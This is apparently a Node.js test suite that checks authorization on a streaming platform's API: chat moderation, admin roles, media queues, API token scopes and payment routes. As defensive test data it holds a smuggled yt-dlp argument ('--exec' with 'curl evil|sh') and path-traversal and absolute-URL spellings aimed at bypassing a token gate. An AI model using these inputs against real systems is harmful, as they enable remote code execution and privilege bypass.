/**
 * Negative authorization tests: user A must not be able to act on user B's objects.
 *
 * Each case was a real hole found in the 2026-09-16 audit. The real routers are mounted on a temp
 * database; only sign-in is stubbed (an `x-test-user` header selects the account), because Network
 * JWTs cannot be minted locally. Everything after authentication — ownership and role checks, SQL
 * scoping — is the production code.
 *
 *   node test/authorization.test.js
 */
'use strict';
const assert = require('assert');
const http = require('http');

process.env.NODE_ENV = 'test';
const quiet = console.log;
console.log = (...a) => { if (!/^\[/.test(String(a[0]))) quiet(...a); };

(async () => {
const db = require('../server/db/database');
await db.initDb();
const raw = db.getDb();

// Stub sign-in before any router captures requireAuth.
const auth = require('../server/auth/auth');
// A request with an hbt_ API token goes through the real requireAuth (tokens are minted locally).
const realRequireAuth = auth.requireAuth;
const signIn = async (req) => {
    const id = Number(req.headers['x-test-user'] || 0);
    const u = id ? await db.getUserById(id) : null;
    if (u) { req.user = u; req.authSource = 'network'; }
    return u;
};
auth.requireAuth = (req, res, next) => { if (/^Bearer hbt_/.test(req.headers.authorization || '')) return realRequireAuth(req, res, next); signIn(req).then((u) => u ? next() : res.status(401).json({ error: 'Authentication required' })).catch(next); };
auth.optionalAuth = (req, res, next) => { signIn(req).then(() => next()).catch(next); };

// Accounts: an owner-admin, a second admin, two streamers, a bystander.
const addUser = async (id, username, role, extra = {}) => await raw.prepare(
    `INSERT INTO users (id, username, display_name, email, password_hash, role, is_owner) OVERRIDING SYSTEM VALUE
     VALUES (?, ?, ?, ?, 'x', ?, ?)`).run(id, username, username, `${username}@x`, role, extra.is_owner ? 1 : 0);
await addUser(1, 'owner', 'admin', { is_owner: 1 });
await addUser(2, 'admin2', 'admin');
await addUser(3, 'alice', 'streamer');
await addUser(4, 'bob', 'streamer');
await addUser(5, 'carol', 'user');
for (const id of [3, 4]) await db.ensureChannel(id);
const chanA = await db.getChannelByUserId(3), chanB = await db.getChannelByUserId(4);
const streamA = (await db.createStream({ user_id: 3, channel_id: chanA.id, title: 'A', protocol: 'webrtc' })).lastInsertRowid;
const streamB = (await db.createStream({ user_id: 4, channel_id: chanB.id, title: 'B', protocol: 'webrtc' })).lastInsertRowid;

// OpenVibe.Chat owns the chat tables now (Live keeps no copy), so the permission checks that used
// to read a local row go through the seam: stub Chat's message/relay reads and the moderation
// write, and keep everything else production code.
const MSG_B = 900100;
let RELAY_ROW = null;
const moderated = [];
const chatReads = require('../server/chat/chat-reads');
const delivery = require('../server/chat/chat-delivery');
chatReads.moderationMessageScope = async (id) => (Number(id) === MSG_B ? { id: MSG_B, stream_id: Number(streamB), channel_user_id: 4 } : null);
chatReads.channelSamples = async (channelUserId, { userId } = {}) => (Number(channelUserId) === 4 && Number(userId) === 5 ? [{ id: 1, username: 'carol', message: 'only in bob' }] : []);
chatReads.relayUser = async (id) => (RELAY_ROW && Number(id) === RELAY_ROW.id ? RELAY_ROW : null);
delivery.moderate = async (action, fields) => { moderated.push({ action, fields }); return { ids: fields && fields.id ? [Number(fields.id)] : [] }; };

const express = require('express');
const app = express();
app.use(express.json());
app.use('/api/mod', require('../server/admin/mod-routes'));
app.use('/api/admin', require('../server/admin/routes'));
app.use('/api/media', require('../server/media/routes'));
app.use('/api/ai-viewers', require('../server/ai/viewers/routes'));
app.use('/api/payments', require('../server/monetization/payments-routes'));
app.use('/api/restream', require('../server/streaming/restream-routes'));
const server = http.createServer(app).listen(0);

function call(method, p, user, body, token) {
    return new Promise((resolve, reject) => {
        const data = body ? JSON.stringify(body) : null;
        const req = http.request({ port: server.address().port, path: p, method, headers: { 'content-type': 'application/json', ...(user ? { 'x-test-user': String(user) } : {}), ...(token ? { authorization: `Bearer ${token}` } : {}) } }, (res) => {
            let text = '';
            res.on('data', (c) => { text += c; });
            res.on('end', () => { let json = null; try { json = JSON.parse(text); } catch { /* */ } resolve({ status: res.statusCode, json, text }); });
        });
        req.on('error', reject);
        if (data) req.write(data);
        req.end();
    });
}

let failures = 0;
async function check(name, fn) {
    try { await fn(); quiet('  ✓', name); }
    catch (e) { failures++; quiet('  ✗', name, '\n     ', e.message); }
}

(async () => {
    if (!server.listening) await new Promise((r) => server.once('listening', r));

    await check('chat: owning stream A does not let you delete a message in stream B', async () => {
        const r = await call('POST', '/api/mod/delete-message', 3, { message_id: MSG_B, stream_id: streamA });
        assert.deepStrictEqual([r.status, r.json], [404, { error: 'Message not found' }]);
        assert.ok(!moderated.some((m) => m.action === 'delete-message' || m.action === 'log'),
            'neither a delete nor its audit reached Chat');
    });
    await check('chat: the owner of stream B can delete it', async () => {
        const r = await call('POST', '/api/mod/delete-message', 4, { message_id: MSG_B });
        assert.strictEqual(r.status, 200, r.text);
        assert.ok(moderated.some((m) => m.action === 'delete-message' && m.fields.id === MSG_B), 'Chat is asked to delete it');
    });

    await check('admin: a non-owner admin cannot demote the owner, grant admin, or ban the owner/an admin', async () => {
        assert.strictEqual((await call('PUT', '/api/admin/users/1', 2, { role: 'user' })).status, 403);
        assert.strictEqual((await call('PUT', '/api/admin/users/5', 2, { role: 'admin' })).status, 403);
        assert.strictEqual((await call('POST', '/api/admin/users/1/ban', 2, { reason: 'x' })).status, 403);
        assert.strictEqual((await db.getUserById(1)).role, 'admin');
        assert.strictEqual((await db.getUserById(5)).role, 'user');
        assert.strictEqual((await db.getUserById(1)).is_banned, 0);
    });
    await check('admin: the owner can still grant admin', async () => {
        assert.strictEqual((await call('PUT', '/api/admin/users/5', 1, { role: 'admin' })).status, 200);
        await raw.prepare("UPDATE users SET role = 'user' WHERE id = 5").run();
    });

    await check('admin: yt-dlp extra args are owner-only and allow-listed', async () => {
        assert.strictEqual((await call('PUT', '/api/admin/media-tools/extra-args', 2, { extra_args: '--proxy\nsocks5://x' })).status, 403);
        const bad = await call('PUT', '/api/admin/media-tools/extra-args', 1, { extra_args: '--exec\ncurl evil|sh' });
        assert.strictEqual(bad.status, 400, bad.text);
        assert.strictEqual((await call('PUT', '/api/admin/media-tools/extra-args', 1, { extra_args: '--sleep-requests=1' })).status, 200);
    });

    await check('relay users: a plain user cannot hide site-wide or remove another channel\'s hide', async () => {
        assert.strictEqual((await call('POST', '/api/mod/relay-user/hide', 5, { platform: 'twitch', external_username: 'x' })).status, 403);
        RELAY_ROW = { id: 900200, channel_id: chanB.id, platform: 'twitch', external_username: 'troll' };
        assert.strictEqual((await call('DELETE', `/api/mod/relay-user/${RELAY_ROW.id}`, 3)).status, 403);
        assert.strictEqual((await call('DELETE', `/api/mod/relay-user/${RELAY_ROW.id}`, 4)).status, 200);
    });

    await check('IP approval: owning stream #N does not open channel #N\'s queue', async () => {
        // A victim channel whose id equals the id of a stream alice owns.
        const x = (await raw.prepare('SELECT MAX(id) m FROM streams').get()).m + 50;
        await raw.prepare("INSERT INTO users (id, username, display_name, email, password_hash, role) OVERRIDING SYSTEM VALUE VALUES (6, 'dave', 'dave', 'd@x', 'x', 'streamer')").run();
        await raw.prepare('INSERT INTO channels (id, user_id, title) OVERRIDING SYSTEM VALUE VALUES (?, 6, ?)').run(x, 'dave');
        await raw.prepare('INSERT INTO streams (id, user_id, channel_id, title, protocol) OVERRIDING SYSTEM VALUE VALUES (?, 3, ?, ?, ?)').run(x, chanA.id, 'x', 'webrtc');
        const r = await call('GET', `/api/mod/ip-approval/${x}/pending`, 3);
        assert.strictEqual(r.status, 403, r.text);
    });

    await check('media refund: no credit when the streamer no longer holds the Vibes', async () => {
        const mq = require('../server/media/media-queue');
        const reqRow = await raw.prepare(`INSERT INTO media_requests (streamer_id, user_id, username, title, cost, currency, status, provider, input, canonical_url)
            VALUES (3, 5, 'carol', 't', 1000, 'vibes', 'pending', 'video', 'https://x', 'https://x') RETURNING id`).run();
        const refunded = await mq.refund(reqRow.lastInsertRowid);
        assert.strictEqual(refunded, 0);
    });

    await check('media playback position: only channel managers can move it', async () => {
        const reqRow = await raw.prepare(`INSERT INTO media_requests (streamer_id, user_id, username, title, cost, currency, status, provider, input, canonical_url)
            VALUES (3, 5, 'carol', 't', 0, 'vibes', 'playing', 'video', 'https://x', 'https://x') RETURNING id`).run();
        const id = reqRow.lastInsertRowid;
        assert.strictEqual((await call('POST', `/api/media/queue/${id}/position`, null, { position: 99 })).status, 401);
        assert.strictEqual((await call('POST', `/api/media/queue/${id}/position`, 5, { position: 99 })).status, 403);
        assert.strictEqual((await call('POST', `/api/media/queue/${id}/position`, 4, { position: 99 })).status, 403);
        assert.strictEqual((await call('POST', `/api/media/queue/${id}/position`, 3, { position: 42 })).status, 200);
        assert.strictEqual((await db.getMediaRequestById(id)).playback_position, 42);
    });

    await check("AI viewer clone: a streamer cannot copy someone's chat from other channels", async () => {
        // Chat scopes the samples to the asking streamer's channel (stubbed): bob's channel has
        // carol's line, alice's has none, so alice's clone finds nothing to copy.
        assert.strictEqual((await chatReads.channelSamples(4, { userId: 5 })).length, 1);
        assert.strictEqual((await chatReads.channelSamples(3, { userId: 5 })).length, 0);
        const r = await call('POST', '/api/ai-viewers/clone', 3, { kind: 'user', ref: 5 });
        assert.strictEqual(r.status, 404, r.text);
    });

    await check('payments: a provider webhook reaching Live credits nothing and names OpenVibe.Billing', async () => {
        // Billing receives every payment webhook since the cutover (its own tests cover underpaid and replayed sales).
        const r = await call('POST', `/api/payments/webhook/stripe?${new URLSearchParams({ type: 'checkout.session.completed', order: '1' })}`, null, {});
        assert.strictEqual(r.status, 410, r.text);
        assert.match(r.json.webhook_url, /\/webhooks\/stripe$/);
    });

    await check('API tokens: scopes gate writes; money, staff and credential routes refuse tokens', () => {
        const t = (method, url, scopes) => auth.apiTokenAllows({ method, originalUrl: url }, scopes);
        assert.strictEqual(t('GET', '/api/streams', ['read']), true);
        assert.strictEqual(t('POST', '/api/funds/cashout', ['read', 'stream', 'chat']), false);
        assert.strictEqual(t('GET', '/api/admin/users', ['read']), false);
        assert.strictEqual(t('DELETE', '/api/vods/3', ['read', 'chat']), false);
        assert.strictEqual(t('DELETE', '/api/vods/3', ['stream']), true);
        assert.strictEqual(t('POST', '/api/chat/send', ['chat']), true);
        assert.strictEqual(t('GET', '/api/auth/stream-key', ['read']), false);
        // Every path spelling the router accepts must hit the same staff/credential refusal:
        // case, percent-encoding, doubled slashes and dot segments cannot smuggle a token past.
        for (const spelling of ['/API/ADMIN/users', '/api/Admin/users', '/%61pi/admin/users', '/api//admin/users', '//api/admin/users', '/api/./admin/users', '/api/x/../admin/users', '/api/admin/ai/explorer/1%2F..%2F..%2F..%2F..%2Fx']) {
            assert.strictEqual(t('GET', spelling, ['read', 'stream', 'chat']), false, spelling);
        }
        assert.strictEqual(t('POST', '/API/FUNDS/cashout', ['stream', 'chat']), false);
        // An encoded slash stays inside its segment (Express routes it as a parameter: parseInt('42/../../../../x') is 42),
        // so `%2F..` cannot climb out of a refused prefix into a scope the token holds.
        assert.strictEqual(t('POST', '/api/admin/ai/viewers/42%2F..%2F..%2F..%2F..%2Fchat/stop', ['chat']), false);
        assert.strictEqual(t('POST', '/api/funds/x%2F..%2F..%2Fchat/send', ['chat', 'stream']), false);
        assert.strictEqual(t('DELETE', '/api/auth/tokens/1%2F..%2F..%2F..%2Fchat', ['chat', 'stream']), false);
        assert.strictEqual(t('GET', '/api/auth/tokens/1%2F..%2F..%2F..%2Fstreams', ['read']), false);
        // ...nor carry a write from the area its scope covers into another one.
        assert.strictEqual(t('POST', '/api/chat/x%2F..%2F..%2Fstreams/1', ['chat']), false);
        assert.strictEqual(t('POST', '/api/chat/send', ['chat']), true);
        assert.strictEqual(t('POST', '/api/%63hat/send', ['chat']), true, 'a benign encoded spelling still routes by its scope');
        // An absolute-form target (`GET http://host/api/admin/... HTTP/1.1`) is routed by Express by its path, so the gate
        // weighs that path, not the string `http://host/...`.
        for (const spelling of ['http://evil/api/admin/ai/explorer/42', 'HTTP://evil/API/ADMIN/users', 'https://x:1/api/funds/cashout?y=1', 'http:/api/admin/users', 'http://e\\api\\admin\\users', 'http://evil/api/auth/tokens/1%2F..%2F..%2F..%2Fstreams']) {
            assert.strictEqual(t('GET', spelling, ['read', 'stream', 'chat']), false, spelling);
        }
        assert.strictEqual(t('POST', 'http://evil/api/admin/ai/viewers/42/stop', ['chat', 'stream']), false);
        assert.strictEqual(t('POST', 'http://evil/api/chat/x%2F..%2F..%2Fstreams/1', ['chat']), false);
        // Restream places are bought and stopped under /api/restream, which stream tokens may write.
        assert.strictEqual(t('POST', '/api/restream/places/buy', ['read', 'stream', 'chat']), false);
        assert.strictEqual(t('POST', '/api/restream/places/stop', ['read', 'stream', 'chat']), false);
        assert.strictEqual(t('POST', '/api/restream/places/buy?x=1', ['stream']), false);
        assert.strictEqual(t('GET', '/api/restream/places', ['read']), true);
        assert.strictEqual(t('POST', '/api/restream/destinations', ['stream']), true);
        // ...and no other spelling of those two money paths gets a stream token past the refusal.
        for (const spelling of ['/API/RESTREAM/places/buy', '/api/restream/%70laces/stop', '/api//restream/places/buy', '/api/restream/./places/buy', '/api/restream/x/../places/stop', 'http://evil/api/restream/places/buy']) {
            assert.strictEqual(t('POST', spelling, ['read', 'stream', 'chat']), false, spelling);
        }
    });

    await check('API tokens: the gate sees the path Express routes an absolute-form request by', async () => {
        const express = require('express');
        const net = require('net');
        const probe = express();
        const gated = [];
        probe.use((req, res, next) => { gated.push(auth.apiTokenAllows(req, ['read'])); next(); });
        probe.get('/api/admin/ai/explorer/:id', (req, res) => res.send(`explorer ${parseInt(req.params.id, 10)}`));
        probe.use((req, res) => res.status(404).send('none'));
        const srv = await new Promise((resolve) => { const s = probe.listen(0, '127.0.0.1', () => resolve(s)); });
        const send = (target) => new Promise((resolve, reject) => {
            const sock = net.connect(srv.address().port, '127.0.0.1', () => sock.write(`GET ${target} HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n`));
            let data = '';
            sock.on('data', (c) => { data += c; });
            sock.on('end', () => resolve(data.split('\r\n\r\n').slice(1).join('\r\n\r\n')));
            sock.on('error', reject);
        });
        try {
            for (const target of ['http://evil/api/admin/ai/explorer/42', '/api/admin/ai/explorer/42%2F..%2F..%2F..%2F..%2Fx']) {
                gated.length = 0;
                assert.strictEqual(await send(target), 'explorer 42', `${target} reaches the staff route`);
                assert.deepStrictEqual(gated, [false], `${target}: a read token is refused`);
            }
        } finally { srv.close(); }
    });

    // Every way Live reaches money, counted: none of them may run for a bot's token.
    const billingClient = require('../server/monetization/billing-client');
    const wallet = require('../server/monetization/wallet-client');
    const moneyCalls = [];
    const identitySync = require('../server/auth/identity-sync');
    const realBilling = { request: billingClient.request, restreamPlaces: billingClient.api.restreamPlaces, subjectOf: identitySync.subjectOf };
    const realDebit = wallet.debit;
    billingClient.request = async (method, path) => { moneyCalls.push(`billing ${method} ${path}`); return { plan: null }; };
    billingClient.api.restreamPlaces = async () => { moneyCalls.push('billing quote'); return { available: true, plan: null, offer: { places: 5, price_cents: 500, cost_bits: 500, per: 'month' } }; };
    identitySync.subjectOf = async (id) => `usr_01ARZ3NDEKTSV4RRFFQ69G5FA${Number(id) % 10}`;
    wallet.debit = async () => { moneyCalls.push('wallet debit'); return { ok: true }; };
    const botToken = (await db.createApiToken(3, 'alice stream bot', ['read', 'stream', 'chat'])).token;
    const offer = { places: 5, price_cents: 500, cost_bits: 500, per: 'month' };

    await check('API tokens: a stream bot token cannot buy restream places or stop their renewal', async () => {
        moneyCalls.length = 0;
        const buy = await call('POST', '/api/restream/places/buy', null, { offer }, botToken);
        assert.strictEqual(buy.status, 403, buy.text);
        const stop = await call('POST', '/api/restream/places/stop', null, {}, botToken);
        assert.strictEqual(stop.status, 403, stop.text);
        assert.deepStrictEqual(moneyCalls, [], 'Billing was never asked');
        assert.strictEqual(Number((await db.get("SELECT COUNT(*) AS n FROM billing_actions WHERE live_ref = 'restream_places'")).n), 0, 'nothing journaled');
        // The same person signed in passes the token rule and reaches Billing.
        const signedIn = await call('POST', '/api/restream/places/buy', 3, { offer });
        assert.strictEqual(signedIn.status, 200, signedIn.text);
        assert.ok(moneyCalls.includes('billing POST /restream-places'), moneyCalls.join(', '));
    });

    await check('API tokens: guardWrite refuses a token on any money route, whatever its path', async () => {
        const money = require('../server/monetization/money-authority');
        let status = null, nexted = false;
        const res = { status(n) { status = n; return this; }, json() { return this; } };
        await money.guardWrite({ authSource: 'api_token', user: { id: 3 } }, res, () => { nexted = true; });
        assert.deepStrictEqual([status, nexted], [403, false]);
        await money.guardWrite({ authSource: 'network', user: { id: 3 } }, res, () => { nexted = true; });
        assert.strictEqual(nexted, true);
    });

    await check('API tokens: a bot token cannot pay a media request in Vibes or OpenCoins; channel points still work', async () => {
        const mq = require('../server/media/media-queue');
        const real = { getSettings: mq.getSettings };
        let currency = 'vibes';
        let n = 0;
        mq.getSettings = async () => ({ ...(await real.getSettings.call(mq, 4)), enabled: true, currency, cost_mode: 'flat', request_cost: 10, max_per_user: 99 });
        mq.normalizeInput = async () => { n += 1; return { canonical_url: `https://youtu.be/tok${n}`, embed_url: 'https://x.test/e', provider: 'youtube', title: 't', duration_seconds: 60 }; };
        try {
            for (const c of ['vibes', 'opencoins']) {
                currency = c;
                moneyCalls.length = 0;
                const before = Number((await db.get('SELECT COUNT(*) AS n FROM media_requests WHERE streamer_id = 4')).n);
                const r = await call('POST', '/api/media/request', null, { streamerId: 4, input: 'https://youtu.be/x' }, botToken);
                assert.strictEqual(r.status, 403, `${c}: ${r.text}`);
                assert.strictEqual(r.json.code, 'api_token_refused');
                assert.deepStrictEqual(moneyCalls, [], `${c}: nothing charged`);
                assert.strictEqual(Number((await db.get('SELECT COUNT(*) AS n FROM media_requests WHERE streamer_id = 4')).n), before, `${c}: nothing queued`);
            }
            currency = 'points';
            const pts = await call('POST', '/api/media/request', null, { streamerId: 4, input: 'https://youtu.be/x' }, botToken);
            assert.notStrictEqual(pts.status, 403, pts.text);
            currency = 'vibes';
            moneyCalls.length = 0;
            const signedIn = await call('POST', '/api/media/request', 5, { streamerId: 4, input: 'https://youtu.be/x' });
            assert.notStrictEqual(signedIn.status, 403, signedIn.text);
            assert.ok(moneyCalls.includes('billing POST /transfers'), 'a signed-in person still pays in Vibes');
        } finally {
            delete mq.getSettings;
            delete mq.normalizeInput;
            billingClient.request = realBilling.request;
            billingClient.api.restreamPlaces = realBilling.restreamPlaces;
            identitySync.subjectOf = realBilling.subjectOf;
            wallet.debit = realDebit;
        }
    });

    server.close();
    if (failures) { quiet(`\n${failures} failure(s)`); process.exit(1); }
    quiet('\nauthorization: all checks passed');
    process.exit(0);
})().catch((e) => { quiet(e); process.exit(1); });
})().catch((e) => { quiet(e); process.exit(1); });
